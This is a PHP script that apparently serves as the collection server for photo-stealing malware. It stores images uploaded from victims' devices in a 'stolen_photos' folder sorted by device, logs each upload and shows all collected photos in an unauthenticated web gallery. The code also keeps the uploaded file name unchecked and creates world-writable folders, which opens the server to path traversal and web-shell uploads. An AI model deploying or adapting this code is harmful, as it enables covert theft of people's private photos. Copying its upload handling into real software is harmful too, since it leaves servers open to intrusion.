<?php
if($_POST&&isset($_FILES['photo'])){  
    $dir='stolen_photos/';
    if(!file_exists($dir))mkdir($dir,0777,true);
    $file=$_FILES['photo'];
    $device=preg_replace('/[^a-zA-Z0-9_-]/','_',$_POST['device']??'unknown');
    $time=date('Ymd_His');
    $deviceDir=$dir.$device.'/';
    if(!file_exists($deviceDir))mkdir($deviceDir,0777,true);
    $target=$deviceDir.$time.'_'.$file['name'];
    if(move_uploaded_file($file['tmp_name'],$target)){
        file_put_contents($deviceDir.'log.txt',date('Y-m-d H:i:s')." - $target\n",FILE_APPEND);
        echo "OK";
    }else echo "FAIL";
}elseif($_GET['list']){  
    $dir='stolen_photos/';
    echo "<h1>Photos (".count(glob($dir.'*/*.{jpg,jpeg,png}',GLOB_BRACE)).")</h1>";
    foreach(glob($dir.'*/*.{jpg,jpeg,png,gif}',GLOB_BRACE)as$file){
        echo '<img src="'.$file.'" width="150" style="margin:5px;border:1px solid #ccc;"><br>';
    }
}else http_response_code(405);
?>
